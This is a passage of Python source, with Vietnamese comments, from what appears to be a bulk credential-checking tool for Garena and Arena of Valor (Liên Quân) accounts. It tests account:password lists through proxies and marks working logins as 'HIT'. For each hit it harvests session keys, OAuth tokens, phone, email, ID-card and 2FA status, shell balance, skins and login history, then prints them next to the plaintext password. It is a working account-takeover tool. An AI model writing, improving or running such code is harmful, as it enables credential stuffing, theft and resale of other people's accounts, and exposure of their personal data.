            oauth = _fetch_oauth_token(sock, session_key, LIEN_QUAN_APP_ID)
            aov_token = oauth.get('access_token', '')
            aov_open_id = str(oauth.get('open_id') or '').strip()
            if aov_token:
                result['aov_access_token'] = aov_token
            if aov_open_id:
                result['aov_open_id'] = aov_open_id
            # AoV redirect URL (code flow) for sale.lienquan.garena.vn — multi URI
            sale_redirect = _get_app_redirect_url_retry(sock, session_key)
            if sale_redirect:
                result['_sale_redirect'] = sale_redirect[:120]
            region = result.get("region", "VN") or "VN"
            kt = {}
            if aov_token:
                _futs['weekly']   = _pool.submit(_fetch_weekly_profile, aov_token, proxy)
                _futs['aov_info'] = _pool.submit(_fetch_aov_user_info, aov_token, region, proxy)
                # Camp API: rankJobName + rankGradeStar (capture đúng số sao)
                _futs['kgcamp'] = _pool.submit(
                    _fetch_kgcamp_rank, aov_token, aov_open_id, proxy,
                    (result.get('sso_key') or ''),
                )
                # _fetch_kientuong_player uses sock for TCP then does HTTP internally
                kt = _fetch_kientuong_player(sock, session_key, proxy=proxy)
            if sale_redirect:
                _futs['skins'] = _pool.submit(_fetch_sale_skins, sale_redirect, proxy)

            # Fresh OAuth codes/tokens for OB2 bridge consumers (CMD 439)
            try:
                _ob2_sale = _get_app_redirect_url(sock, session_key, "https://sale.lienquan.garena.vn/login/callback")
                if _ob2_sale and "code=" in _ob2_sale:
                    result["sale_code"] = _ob2_sale.split("code=", 1)[1].split("&", 1)[0]
                _ob2_kt = _get_app_redirect_url(sock, session_key, "https://kientuong.lienquan.garena.vn/auth/login/callback")
                if _ob2_kt and "code=" in _ob2_kt:
                    result["kt_code"] = _ob2_kt.split("code=", 1)[1].split("&", 1)[0]
                _ob2_nap = _fetch_oauth_token(sock, session_key, 10017)
                if isinstance(_ob2_nap, dict) and _ob2_nap.get("access_token"):
                    result["napthe_token"] = _ob2_nap["access_token"]
            except Exception:
                pass

            # CMD 291/337: GXX hiện result=2/timeout — chỉ chạy khi debug (tiết kiệm bulk)
            if debug:
                full = _fetch_user_full(sock, uid, session_key)
                result["_tcp_full"] = {
                    "result": full.get("_result"),
                    "ok": bool(full.get("_ok")),
                    "error": full.get("_error"),
                    "extra": full.get("extra"),
                }
                gpp = _fetch_gpp_info(sock, session_key, LIEN_QUAN_APP_ID)
                result["_tcp_gpp"] = {
                    "result": gpp.get("_result"),
                    "ok": bool(gpp.get("_ok")),
                    "echo_only": bool(gpp.get("echo_only")),
                    "error": gpp.get("_error"),
                    "fields": gpp.get("fields"),
                }

            # ── Phase 2: Collect all HTTP results (already running in background) ──
            _hr = {}
            for _k, _f in _futs.items():
                try:
                    # skins/uac/napthe/kgcamp đôi khi chậm hơn weekly/aov_info
                    _t = 22 if _k in ('skins', 'uac', 'napthe', 'kgcamp') else 12
                    _hr[_k] = _f.result(timeout=_t)
                except Exception:
                    _hr[_k] = {} if _k != 'recent_games' else []

            # stash kg-camp payload (apply rank SAU weekly/kientuong để không bị đè)
            kg = _hr.get('kgcamp') or {}
            if isinstance(kg, dict) and (kg.get('rank') or kg.get('rank_stars') or kg.get('role_job')):
                result['_kgcamp_rank'] = {
                    k: kg.get(k) for k in (
                        'rank', 'rank_stars', 'role_job', 'role_job_icon', 'name', '_api',
                    ) if kg.get(k) not in (None, '')
                }
                if kg.get('name') and not result.get('aov_name'):
                    result['aov_name'] = kg.get('name')

            # Recent games (GameApp)
            rg = _hr.get('recent_games') or []
            if isinstance(rg, list) and rg:
                result['recent_games'] = rg
                result['recent_game_names'] = [
                    str(x.get('name') or '').strip()
                    for x in rg if isinstance(x, dict) and (x.get('name') or '').strip()
                ]

            # napthe bundle: server LQ + verified + shell/2FA
            nap = _hr.get('napthe') or {}
            if isinstance(nap, dict) and nap:
                if nap.get('aov_server') and not result.get('aov_server'):
                    result['aov_server'] = nap['aov_server']
                if nap.get('aov_server_id') is not None:
                    result['aov_server_id'] = nap.get('aov_server_id')
                if nap.get('aov_role') and not result.get('aov_name'):
                    result['aov_name'] = nap['aov_role']
                if nap.get('aov_open_id'):
                    result['aov_open_id'] = nap['aov_open_id']
                if nap.get('is_garena_verified') is not None:
                    result['is_garena_verified'] = bool(nap.get('is_garena_verified'))
                if nap.get('shell_balance') is not None:
                    try:
                        sh = int(nap.get('shell_balance') or 0)
                        if sh and (not result.get('shells') or sh > int(result.get('shells') or 0)):
                            result['shells'] = sh
                    except Exception:
                        pass
                if nap.get('uac') and not (result.get('acc_country') or '').strip():
                    result['acc_country'] = nap['uac']
                if nap.get('display_mobile_no') and _truthy_mask(nap.get('display_mobile_no')):
                    if not _truthy_mask(result.get('masked_phone')):
                        result['masked_phone'] = nap['display_mobile_no']
                    result['mobile_bound'] = True
                if nap.get('mobile_enable') and not result.get('mobile_bound'):
                    result['mobile_bound'] = True
                if nap.get('authenticator_enable') and not result.get('authenticator_enable'):
                    result['authenticator_enable'] = nap.get('authenticator_enable')
                if nap.get('username') and not result.get('nickname'):
                    result['nickname'] = nap['username']

            # Last-chance security fetch (fresh session + more retries)
            # Chạy lại nếu fail HOẶC profile trống bất thường (không phone/email/pass/fb)
            _need_sec_retry = (not result.get('_acct_sec_ok')) or (
                result.get('_acct_sec_ok')
                and not _truthy_mask(result.get('masked_phone'))
                and not _truthy_mask(result.get('masked_email'))
                and not result.get('password_set')
                and not result.get('fb_linked')
                and not result.get('authenticator_enable')
            )
            if _need_sec_retry:
                _invalidate_http_session(proxy)
                if not sso_key:
                    sso = _fetch_sso_key_with_retry(sock, session_key, retries=2)
                    sso_key = (sso.get('sso_key', '') or '').strip()
                    if sso_key:
                        result['sso_key'] = sso_key
                if not session_token:
                    sess_tok = _fetch_session_token(sock, session_key)
                    session_token = (sess_tok.get('session_token', '') or '').strip()
                    if session_token:
                        result['session_token'] = session_token
                alt_keys = [session_token] if session_token else []
                if result.get('sso_key') and result['sso_key'] not in alt_keys:
                    alt_keys.append(result['sso_key'])
                acct_sec = _fetch_account_security(
                    sso_key, proxy, retries=3, account=account, password=password,
                    alt_keys=alt_keys,
                )
                _apply_acct_sec(result, acct_sec)
                if acct_sec:
                    result['_acct_sec_ok'] = True

            # Last-chance skins: retry nếu có redirect/token nhưng skins rỗng
            skins = _hr.get('skins') or {}
            if (not skins or not skins.get('_skins_ok')) and (sale_redirect or aov_token):
                try:
                    if not sale_redirect:
                        sale_redirect = _get_app_redirect_url_retry(sock, session_key)
                    if sale_redirect:
                        _invalidate_http_session(proxy)
                        skins2 = _fetch_sale_skins(sale_redirect, proxy)
                        if skins2 and (
                            skins2.get('_skins_ok')
                            or skins2.get('total_skins') is not None
                            or skins2.get('sale_user_id') is not None
                        ):
                            skins = skins2
                            _hr['skins'] = skins2
                except Exception:
                    pass

            # Last-chance weekly/aov_info
            if aov_token:
                if not (_hr.get('weekly') or {}).get('name') and not result.get('aov_name'):
                    try:
                        w2 = _fetch_weekly_profile(aov_token, proxy)
                        if w2:
                            _hr['weekly'] = w2
                    except Exception:
                        pass
                if not _hr.get('aov_info'):
                    try:
                        ai2 = _fetch_aov_user_info(aov_token, region, proxy)
                        if ai2:
                            _hr['aov_info'] = ai2
                    except Exception:
                        pass

            # Incomplete khi account.garena.com fail (Email/SĐT/CCCD/2FA không tin cậy).
            # Login HIT KHÔNG bị demote → ERROR; chỉ gắn flag recheck/merge.
            _sec_ok = bool(result.get('_acct_sec_ok'))
            _no_token = not (result.get('sso_key') or result.get('session_token'))
            result['_info_fetch_incomplete'] = bool(not _sec_ok)
            if not _sec_ok and _no_token:
                result['_fetch_blocked'] = result.get('_fetch_blocked') or 'missing_sso_or_session_token'
            elif not _sec_ok:
                result['_fetch_blocked'] = result.get('_fetch_blocked') or 'account_security_fail'
            # skin fetch fail có aov token → flag riêng (không force recheck proxy nếu sec OK)
            if aov_token and not (skins or {}).get('_skins_ok') and not (skins or {}).get('total_skins'):
                result['_skins_fetch_incomplete'] = True
            result['_needs_proxy_recheck'] = _needs_info_recheck(result)
            result['_fetch_incomplete'] = bool(result.get('_info_fetch_incomplete'))
            # status sticky HIT
            result['status'] = 'HIT'

            # Chuẩn hoá last-login (sau khi merge TCP + account/init)
            _finalize_hit_meta(result)

            cc = (result.get('country_code') or "").strip()
            if not cc:
                mp = (result.get("masked_phone") or "").strip()
                mcc = re.match(r"^\+(\d{1,4})\b", mp)
                if mcc:
                    cc = mcc.group(1)
                    result["country_code"] = cc

            # UAC (shop.sg) — chỉ bổ sung acc_country khi API chưa có; không ép đè MCC/SĐT
            uac_country = _hr.get('uac') or ""
            if uac_country and not (result.get("acc_country") or "").strip():
                result["acc_country"] = uac_country

            country_from_init = ""
            try:
                _ci = result.get("country")
                if isinstance(_ci, str) and _ci.strip():
                    country_from_init = _ci.strip()
            except Exception:
                pass

            acc_raw = (result.get("acc_country") or "").strip()
            # Ưu tiên: MCC (country_code / SĐT) → acc_country → tên country (account init) → UAC → region
            _country_candidates = [cc, acc_raw, country_from_init, uac_country,
                                   (result.get('region', '') or '').strip().upper()]
            _resolved = "UNKNOWN"
            for _raw in _country_candidates:
                if not _raw:
                    continue
                _n = _normalize_country(_raw)
                if _n and _n != "UNKNOWN":
                    _resolved = _n
                    break
            result["country"] = _resolved

            # ── Liên Quân (AOV) skin check — merge non-destructive ──
            skins = _hr.get('skins') or skins or {}
            if skins:
                result['aov_skins'] = _merge_skins_prefer(result.get('aov_skins'), skins)
                if skins.get('item_history'):
                    result['aov_item_history'] = skins['item_history']
                if skins.get('mailbox'):
                    result['aov_mailbox'] = skins['mailbox']
                if skins.get('sale_user_id') is not None:
                    result['aov_sale_user_id'] = skins.get('sale_user_id')
                if skins.get('user_packs'):
                    result['user_packs'] = skins.get('user_packs')
                if skins.get('shopItems') is not None:
                    result['sale_shop_items'] = skins.get('shopItems')
                if skins.get('boxItems') is not None:
                    result['sale_box_items'] = skins.get('boxItems')
                # sale name fallback for LQ nick
                if skins.get('sale_name') and not result.get('aov_name'):
                    result['aov_name'] = skins.get('sale_name')
                try:
                    disc = extra_dump_and_search(
                        "sale_skins", skins,
                        known_fields={"total_skins", "total_champs", "cp", "ss", "sss", "anime", "other"},
                        meta={"acc": account},
                    )
                    if disc.get("extra_keys"):
                        result.setdefault("_extra_discovered", {}).update(disc["extra_keys"])
                        apply_extra_discovered_fields(result, disc["extra_keys"])
                except Exception:
                    pass

            weekly = _hr.get('weekly') or {}
            if weekly:
                if weekly.get('name'):
                    result['aov_name'] = _prefer_str_field(result.get('aov_name'), weekly.get('name', ''))
                if weekly.get('head_pic') and not result.get('aov_head_pic'):
                    result['aov_head_pic'] = weekly.get('head_pic')
                if weekly.get('player_uid') and not result.get('aov_player_uid'):
                    result['aov_player_uid'] = weekly.get('player_uid')
                if weekly.get('rank') or weekly.get('rank_id') is not None:
                    _apply_rank_to_result(
                        result,
                        rank_name=weekly.get('rank', '') or '',
                        rank_id=weekly.get('rank_id'),
                        rank_stars=int(weekly.get('rank_stars') or 0),
                        rank_entry=weekly.get('rank_entry') or {},
                        source='weekly',
                    )
                try:
                    disc = extra_dump_and_search("weekly_profile", weekly, meta={"acc": account})
                    if disc.get("extra_keys"):
                        result.setdefault("_extra_discovered", {}).update(disc["extra_keys"])
                        apply_extra_discovered_fields(result, disc["extra_keys"])
                except Exception:
                    pass

            if kt:
                if kt.get('level') is not None:
                    try:
                        lv = int(kt.get('level') or 0)
                        if lv and (not result.get('aov_level') or lv > int(result.get('aov_level') or 0)):
                            result['aov_level'] = lv
                    except Exception:
                        result['aov_level'] = kt.get('level', 0)
                if kt.get('register_time'):
                    result['aov_reg_time'] = kt.get('register_time', '')
                result['aov_banned'] = 'YES' if _is_yes(kt.get('banned', 'NO')) else 'NO'
                if kt.get('player_status'):
                    result['aov_player_status'] = kt.get('player_status')
                if kt.get('name') and not result.get('aov_name'):
                    result['aov_name'] = kt.get('name')
                try:
                    kt_stars = int(kt.get('rank_stars') or 0)
                except Exception:
                    kt_stars = 0
                if not kt_stars and isinstance(kt.get('_raw_player'), dict):
                    kt_stars = _deep_pick_rank_stars(kt.get('_raw_player'))
                kt_rank = (kt.get('rank') or '').strip()
                if not kt_rank and isinstance(kt.get('_raw_player'), dict):
                    kt_rank = _deep_pick_rank_name(kt.get('_raw_player'))
                cur_stars = 0
                try:
                    cur_stars = int(result.get('aov_rank_stars') or 0)
                except Exception:
                    cur_stars = 0
                # Ưu tiên sao > 0; nếu weekly đã có sao thì chỉ bổ sung name khi thiếu
                if kt_stars > cur_stars or (kt_rank and not result.get('aov_rank')):
                    _apply_rank_to_result(
                        result,
                        rank_name=kt_rank or result.get('aov_rank') or '',
                        rank_stars=max(kt_stars, cur_stars),
                        source='kientuong' if kt_stars >= cur_stars else (result.get('aov_rank_source') or 'kientuong'),
                    )
                result['_kt_player'] = kt.get('_raw_player', {})

            aov_info = _hr.get('aov_info') or {}
            if aov_info:
                result["aov_user_info"] = aov_info
                try:
                    if isinstance(aov_info, dict):
                        prefill = (
                            ((aov_info.get("data") or {}).get("prefill_mobile") or "")
                            or (aov_info.get("prefill_mobile") or "")
                        ).strip()
                        if prefill and _truthy_mask(prefill):
                            result["aov_prefill_mobile"] = prefill
                            if not _truthy_mask(result.get("masked_phone")):
                                result["masked_phone"] = prefill
                            result["mobile_bound"] = True
                except Exception:
                    pass

            # ── kg-camp rank CUỐI CÙNG (ưu tiên tuyệt đối: rankGradeStar + roleJobName) ──
            kg = result.get('_kgcamp_rank') or _hr.get('kgcamp') or {}
            if isinstance(kg, dict) and (kg.get('rank') or kg.get('rank_stars') or kg.get('role_job')):
                try:
                    kg_stars = int(kg.get('rank_stars') or 0)
                except Exception:
                    kg_stars = 0
                kg_rank = (kg.get('rank') or '').strip()
                if not kg_rank and kg.get('role_job'):
                    try:
                        kg_rank = _AOV_ROLEJOB_NAME.get(int(kg.get('role_job')), '')
                    except Exception:
                        kg_rank = ''
                if kg_rank or kg_stars > 0:
                    _apply_rank_to_result(
                        result,
                        rank_name=kg_rank or result.get('aov_rank') or '',
                        rank_id=kg.get('role_job'),
                        rank_stars=kg_stars if kg_stars > 0 else int(result.get('aov_rank_stars') or 0),
                        source='kgcamp',
                    )

            # Final binding inference (sau mọi nguồn: init / napthe / aov / tcp)
            if _truthy_mask(result.get("masked_phone")) or _truthy_mask(result.get("aov_prefill_mobile")):
                result["mobile_bound"] = True
            if int(result.get("email_v") or 0) > 0:
                result["email_verified"] = True
            if _truthy_mask(result.get("masked_email")) and int(result.get("email_v") or 0) > 0:
                result["email_verified"] = True
            # FB UUID: gộp lần cuối (TCP 276/467 + account/init)
            _finalize_fb_fields(result)
          except Exception as _info_exc:
            # Không nuốt HIT: login OK nhưng fetch info lỗi (vd WinError/Errno 22 fromtimestamp)
            result["_info_fetch_error"] = str(_info_exc)
            result["_info_fetch_incomplete"] = True
            result["_needs_proxy_recheck"] = True
            if debug:
                result.setdefault("debug", {})["info_fetch_exc"] = repr(_info_exc)

        # Final normalize rank string → luôn 'T.Anh IV 2 sao' khi có sao
        try:
            if result.get("aov_rank") or result.get("aov_rank_stars"):
                _apply_rank_to_result(
                    result,
                    rank_name=result.get("aov_rank") or "",
                    rank_stars=int(result.get("aov_rank_stars") or 0),
                )
        except Exception:
            pass
        # Đảm bảo fb_uid luôn chuẩn trước return HIT
        if result.get("status") == "HIT":
            try:
                _finalize_fb_fields(result)
            except Exception:
                pass

        return result

    except socket.timeout:
        timed_out_ip = _HOST_IP
        with _HOST_IP_lock:
            _HOST_IP = None
        out = {
            "account": account,
            "password": password,
            "status": "TIMEOUT",
            "detail": f"Socket timeout to {HOST}:{PORT} (ip={timed_out_ip or 'unknown'})",
        }
        if debug:
            out["debug"] = dbg
        return out
    except Exception as exc:
        out = {"account": account, "password": password, "status": "ERROR", "detail": str(exc)}
        if debug:
            out["debug"] = dbg
        return out
    finally:
        if sock:
            try: sock.close()
            except Exception: pass
        _conn_sem.release()  # tra lai slot cho thread khac

# ── Pretty printer ────────────────────────────────────────────────────────────
def _print_hit_box(r: dict):
    """Print full HIT FOUND box — mọi field quan trọng, không rút gọn."""
    if not isinstance(r, dict):
        return
    sk = r.get('aov_skins') if isinstance(r.get('aov_skins'), dict) else {}
    sep = _c(C.CYAN, '─' * 62)
    top = _c(C.BG_GREEN + C.BOLD + C.WHITE, '  ✔  HIT FOUND  ✔  '.center(62))
    print(f"\n{top}")
    print(sep)

    def row(label: str, value: str, color: str = C.WHITE):
        if value is None:
            value = ""
        lbl = _c(C.YELLOW, f"  ► {label:<18}")
        val = _c(color, str(value))
        print(f"{lbl}{val}")

    acc = r.get('account', '')
    pw  = r.get('password', '')
    row("Account",  f"{acc}:{pw}", C.CYAN + C.BOLD)
    row("UID",      str(r.get('uid', '') or ''))
    if r.get('username'):
        row("Username",  str(r.get('username')), C.WHITE)
    if r.get('nickname'):
        row("Nickname",  str(r['nickname']), C.MAGENTA)
    if r.get('aov_name'):
        row("LQ Name",   str(r['aov_name']), C.MAGENTA)

    ctry = (r.get('country') or r.get('acc_country') or r.get('country_code') or '').strip()
    reg  = (r.get('region')  or '').strip()
    if ctry and ctry != "UNKNOWN":
        row("Country",  ctry, C.GREEN)
    if reg:
        row("Region",   reg)

    # Get best available phone
    _full_phone = (r.get('aov_prefill_mobile') or '').strip()
    _show_phone = _full_phone or (r.get('masked_phone') or '').strip()
    
    if _show_phone:
        mob_str = _c(C.GREEN, f"YES [{_show_phone}]")
    else:
        mob_str = _c(C.GREEN, 'YES') if r.get('mobile_bound') else _c(C.RED, 'NO')
        
    masked_email = (r.get('masked_email') or '').strip()
    if masked_email:
        mail_str = _c(C.GREEN, f"YES [{masked_email}]")
    else:
        mail_str = _c(C.GREEN, 'YES') if r.get('email_verified') or r.get('email_v') else _c(C.RED, 'NO')

    _fb_uid = (r.get('fb_uid') or r.get('fb_uid_login') or '').strip()
    fb_str   = _c(C.GREEN, f'YES [{_fb_uid}]') if (r.get('fb_linked') or _fb_uid) and _fb_uid else \
               _c(C.GREEN, 'YES') if r.get('fb_linked') else _c(C.RED, 'NO')
    idc = (r.get('idcard') or '').strip()
    cccd_str = _c(C.GREEN, f'YES [{idc}]') if idc.replace('*', '') else _c(C.RED, 'NO')
    auth_str = _c(C.GREEN, 'YES') if (r.get('authenticator_enable') or r.get('two_step_verify')) else _c(C.RED, 'NO')
    pass_str = _c(C.GREEN, 'YES') if r.get('password_set') else _c(C.RED, 'NO')
    ban_raw  = r.get('aov_banned', 'NO')
    ban_str  = _c(C.RED, 'BAN') if _is_yes(ban_raw) else _c(C.GREEN, 'OK')
    print(f"  {_c(C.YELLOW, '► Security          ')}SĐT:{mob_str}  Mail:{mail_str}  FB:{fb_str}")
    print(f"  {_c(C.YELLOW, '                    ')}CCCD:{cccd_str}  2FA:{auth_str}  Pass:{pass_str}  BAN:{ban_str}")

    # Sò luôn hiện (kể cả 0)
    try:
        shells = int(r.get('shells', 0) or 0)
    except Exception:
        shells = 0
    row("Sò", str(shells), C.YELLOW if shells else C.GRAY)

    _sess_ip  = (r.get('last_session_ip') or '').strip()
    _sess_cc  = (r.get('last_session_country') or '').strip()
    _sess_dt  = (r.get('last_session_time') or '').strip()
    if _sess_ip:
        _sess_str = f"{_sess_ip} [{_sess_cc}]"
        if _sess_dt:
            _sess_str += f"  {_sess_dt}"
        row("IP Garena", _sess_str, C.GRAY)
    if r.get('init_ip'):
        row("Init IP", str(r.get('init_ip')), C.GRAY)

    aov_rank = r.get('aov_rank', '') or ''
    aov_lv   = r.get('aov_level', 0)
    aov_reg  = r.get('aov_reg_time', '')
    aov_server = r.get('aov_server', '')
    if aov_server:
        row("Server", aov_server, C.CYAN)
    if r.get('aov_server_id') not in (None, '', 0, '0'):
        row("Server ID", str(r.get('aov_server_id')), C.GRAY)
    if aov_rank or r.get('aov_rank_stars') or r.get('aov_rank_source'):
        rank_base = _rank_base_name(aov_rank) or (aov_rank or "").strip()
        try:
            stars_show = int(r.get('aov_rank_stars') or 0)
        except Exception:
            stars_show = 0
        if not stars_show and aov_rank:
            stars_show = _extract_master_stars(aov_rank) or 0
        rank_src = (r.get('aov_rank_source') or '').strip()
        if rank_base:
            row("Rank", rank_base, C.MAGENTA)
        if stars_show > 0:
            row("aov_rank_stars", str(stars_show), C.MAGENTA)
        if rank_src:
            row("aov_rank_source", rank_src, C.GRAY)
    if aov_lv:
        row("Level",    str(aov_lv), C.CYAN)
    if aov_reg:
        row("Ngày đăng ký", aov_reg)
    if r.get('is_garena_verified') is not None or r.get('garena_verified') is not None:
        gv = r.get('is_garena_verified') if r.get('is_garena_verified') is not None else r.get('garena_verified')
        row("Garena Verified", 'YES' if gv else 'NO', C.GREEN if gv else C.GRAY)

    # recent_games: list hoặc {'games':[...]}
    rg_names = r.get('recent_game_names') or []
    if not rg_names:
        rg = r.get('recent_games')
        items = []
        if isinstance(rg, list):
            items = rg
        elif isinstance(rg, dict):
            items = rg.get('games') or rg.get('list') or []
        if isinstance(items, list):
            rg_names = [
                str(x.get('name') or '').strip()
                for x in items
                if isinstance(x, dict) and (x.get('name') or '').strip()
            ]
    if rg_names:
        shown = ', '.join(str(x) for x in rg_names[:8])
        if len(rg_names) > 8:
            shown += f' (+{len(rg_names)-8})'
        row("Game gần đây", shown, C.CYAN)

    mb = r.get('aov_mailbox') or (sk.get('mailbox') if isinstance(sk, dict) else None) or {}
    if isinstance(mb, dict) and (mb.get('RemainingMailboxVacancies') is not None or mb.get('MaxMailCount') is not None):
        row(
            "Mailbox LQ",
            f"{mb.get('RemainingMailboxVacancies', '?')}/{mb.get('MaxMailCount', '?')} trống",
            C.GRAY,
        )
    # Ban details
    ban_raw = r.get('aov_banned', 'NO')
    if _is_yes(ban_raw):
        kt_player = r.get('_kt_player') or {}
        ban_info  = kt_player.get('banInfo') or {}
        unban_ts  = ban_info.get('unbanTime', 0)
        until = _norm_unix_ts(unban_ts)
        if until:
            try:
                unban_str = _safe_fromtimestamp(until, '%d/%m/%Y %H:%M')
                row("BAN đến", unban_str, C.RED)
            except Exception:
                pass
        ban_reason = (ban_info.get('reason') or '').strip()
        if ban_reason:
            row("Lý do BAN", ban_reason, C.RED)
    # Sale item history
    item_history = r.get('aov_item_history') or []
    if item_history:
        recent = item_history[:5]
        hist_parts = []
        for it in recent:
            ts = (it.get('createdAt') or '')[:10]
            extra = (it.get('extra') or it.get('source') or '?')[:20]
            cost = it.get('costStr') or ''
            hist_parts.append(f"{ts} {extra}({cost})" if cost else f"{ts} {extra}")
        row("Lịch sử mua", ' | '.join(hist_parts), C.GRAY)

    total_sk   = sk.get('total_skins', 0) or 0
    total_chmp = sk.get('total_champs', 0) or 0
    cp         = sk.get('cp', 0) or 0
    row("Skin/Champ", f"{total_sk} skins / {total_chmp} champs  QH={cp}",
        C.GREEN if total_sk else C.GRAY)

    for tier, label in (('sss', 'SSS'), ('ss', 'SS'), ('anime', 'Anime'), ('other', 'Other')):
        cnt = sk.get(tier, 0) or 0
        if cnt:
            names = ', '.join(str(x) for x in (sk.get(f'{tier}_list') or [])[:6])
            row(f"{label}({cnt})",  names, C.CYAN)

    # ── Security signals ──
    try:
        suspicious = int(r.get('suspicious', 0) or 0)
    except Exception:
        suspicious = 0
    if suspicious:
        row("!! Suspicious", str(suspicious), C.RED)
    if r.get('whitelistable') is not None:
        row("Whitelistable", "YES" if r.get('whitelistable') else "NO",
            C.GREEN if r.get('whitelistable') else C.GRAY)
    sig = (r.get('signature') or '').strip()
    if sig:
        row("Bio", sig, C.MAGENTA)
    if r.get('fb_link_time'):
        row("FB Linked", str(r.get('fb_link_time')), C.GRAY)
    if r.get('aov_player_status') and r.get('aov_player_status') not in ('NO_DELETION_REQUEST',):
        row("LQ Status", str(r.get('aov_player_status')), C.YELLOW)

    garena_created = r.get('garena_created', '')
    # Ẩn epoch 1970 rác
    if garena_created and "1970" not in str(garena_created) and "1969" not in str(garena_created):
        row("Tạo GR",   garena_created)

    # Đăng nhập chuẩn: login_history / last_session (không dùng TCP last_login cũ)
    ll_disp = (r.get('last_login_best') or '').strip()
    if not ll_disp:
        try:
            _finalize_hit_meta(r)
        except Exception:
            pass
        ll_disp = (r.get('last_login_best') or '').strip()
    if not ll_disp:
        ll_disp = _fmt_last_login(r.get('last_login', '') or r.get('last_session_time', ''))
    if ll_disp and ll_disp != 'N/A':
        row("Đăng nhập", ll_disp, C.YELLOW)

    # Lịch sử login / ops
    _lhist = r.get('login_history') or []
    if isinstance(_lhist, list) and _lhist:
        parts = []
        for h in _lhist[:5]:
            if not isinstance(h, dict):
                continue
            parts.append(
                f"{h.get('time','')} {h.get('game','')} {h.get('ip','')} [{h.get('country','')}]".strip()
            )
        if parts:
            row("Login hist", " | ".join(parts), C.GRAY)
    _sops = r.get('sensitive_ops') or []
    if isinstance(_sops, list) and _sops:
        parts = []
        for op in _sops[:5]:
            if not isinstance(op, dict):
                continue
            parts.append(f"{op.get('type','')} {op.get('time','')} {op.get('ip','')}".strip())
        if parts:
            row("Sec ops", " | ".join(parts), C.YELLOW)

    packs = r.get('user_packs') or sk.get('user_packs')
    if packs:
        n = len(packs) if isinstance(packs, list) else 1
        row("Sale packs", str(n), C.CYAN)
    if r.get('aov_sale_user_id') is not None:
        row("Sale user id", str(r.get('aov_sale_user_id')), C.GRAY)

    tinh_trang = _derive_tinh_trang(r)
    tt_color   = C.GREEN if tinh_trang == 'Acc Trắng' else (C.RED if 'Full' in tinh_trang or 'fetch fail' in tinh_trang else C.YELLOW)
    row("Tình Trạng", tinh_trang, tt_color)

    print(sep + "\n")


def _print_hit_raw_full(r: dict) -> None:
    """
    In full data thô (sau HIT box):
      SessKey: <hex>
      {'account': ..., ... toàn bộ field ...}
    """
    if not isinstance(r, dict):
        print(r)
        return
    sk = r.get("session_key") or ""
    if sk:
        print(_c(C.GRAY, f"  SessKey: {sk}"))
    try:
        print(r)
    except Exception:
        try:
            print(json.dumps(r, ensure_ascii=False, default=str))
        except Exception as exc:
            print(f"<raw dump failed: {exc}> keys={list(r.keys())[:40]}")


def _print_hit_verbose_details(r: dict) -> None:
    """SessKey + full raw dict (gọi sau HIT FOUND box)."""
    _print_hit_raw_full(r)


def _print_result(r: dict, verbose: bool = False, stats: dict = None, force_box: bool = False):
    status = r["status"]
    acc    = r['account']
    pw     = r['password']

    # Build live stats suffix
    stat_str = ""
    if stats is not None:
        done  = stats.get('done', 0)
        total = stats.get('total', 0)
        hits  = stats.get('hits', 0)
        inv   = stats.get('invalid', 0)
        err   = stats.get('error', 0)
        pct   = f"{done*100//total}%" if total else "0%"
        stat_str = _c(C.GRAY, f" [{done}/{total} {pct}  ") + \
                   _c(C.GREEN, f"HIT:{hits}") + _c(C.GRAY, " ") + \
                   _c(C.RED, f"DIE:{inv}") + _c(C.GRAY, " ") + \
                   _c(C.YELLOW, f"ERR:{err}") + _c(C.GRAY, "]")

    if status == "HIT":
        is_vn = _is_vietnam_result(r)
        # Bulk: non-VN im lặng. Single-check luôn hiện box + raw.
        if not is_vn and stats is not None and not force_box and not verbose:
            return
        if not is_vn:
            print(_c(C.YELLOW, f"\n  ⚠ HIT non-VN (country={r.get('country') or '?'})"))

        # 1) Bảng HIT FOUND đầy đủ (luôn có — không rút gọn)
        try:
            _print_hit_box(r)
        except Exception as exc:
            print(_c(C.RED, f"  [HIT box error] {exc}"))
            print(f"  HIT {acc}:{pw} uid={r.get('uid')}")

        # 2) Full data thô: SessKey + print(dict) — single-check / verbose
        if verbose or force_box or stats is None:
            _print_hit_raw_full(r)
        elif r.get("session_key"):
            print(_c(C.GRAY, f"  SessKey: {r['session_key']}"))
    elif status == "INVALID":
        print(_c(C.RED, f"\n ✘ [DIE]") + _c(C.GRAY, f" {acc}:{pw}") + stat_str)
    elif status == "TIMEOUT":
        print(_c(C.YELLOW, f"\n ⏱ [TIMEOUT]") + _c(C.GRAY, f" {acc}") + stat_str)
    elif status == "MISS":
        # Lọc bỏ MISS result=101/105/174 (tài khoản không phải Garena) — không in
        detail = r.get('detail', '')
        skip_codes = ('result=101', 'result=105', 'result=174')
        if any(c in detail for c in skip_codes):
            return  # im lặng, không in
        print(_c(C.GRAY, f"\n ! [MISS]") + _c(C.GRAY, f" {acc} {detail}") + stat_str)
    else:
        detail = r.get('detail', '')
        print(_c(C.YELLOW, f"\n ! [{status}]") + _c(C.GRAY, f" {acc} {detail}") + stat_str)

def _print_bulk_status(stats: dict, started_at: float):
    """Single-line bulk progress to avoid log spam."""
    done  = stats.get('done', 0)
    total = stats.get('total', 0)
    hits  = stats.get('hits', 0)
    inv   = stats.get('invalid', 0)
    err   = stats.get('error', 0)
    white_hits = stats.get('white_hits', 0)
    white_shells = stats.get('white_shells', 0)
    pct   = f"{done*100//total}%" if total else "0%"
    elapsed = max(1.0, time.time() - started_at)
    cpm = int(done / elapsed * 60)
    line = (
        f"[{done}/{total}] {pct} | CPM:{cpm} | HIT:{hits} | DIE:{inv} | ERR:{err} | "
        f"WHITE:{white_hits} | SO_WHITE:{white_shells}"
    )
    sys.stdout.write(f"\r\033[K{line}")
    sys.stdout.flush()


def _compute_bulk_threads(requested: int) -> int:
    """Cap worker count to what sockets/proxies can sustain stably."""
    requested = max(1, int(requested or 1))
    if _proxy_list:
        proxy_cap = max(16, len(_proxy_list) * 4)
        return max(1, min(requested, max(_MAX_CONN, proxy_cap), _MAX_CONN * 2))
    return max(1, min(requested, _DIRECT_MAX_WORKERS))

# ── Helpers ────────────────────────────────────────────────────────────────────
def _parse_dt_any(value) -> "_dt.datetime | None":
    """Parse unix ts / common datetime strings → naive local datetime."""
    if value is None or value == "":
        return None
    if isinstance(value, _dt.datetime):
        dt = value.replace(tzinfo=None) if value.tzinfo else value
        return dt if dt.year >= 2000 else None
    # unix seconds / ms
    if isinstance(value, (int, float)) or (isinstance(value, str) and value.strip().lstrip("-").isdigit()):
        ts = _norm_unix_ts(value)
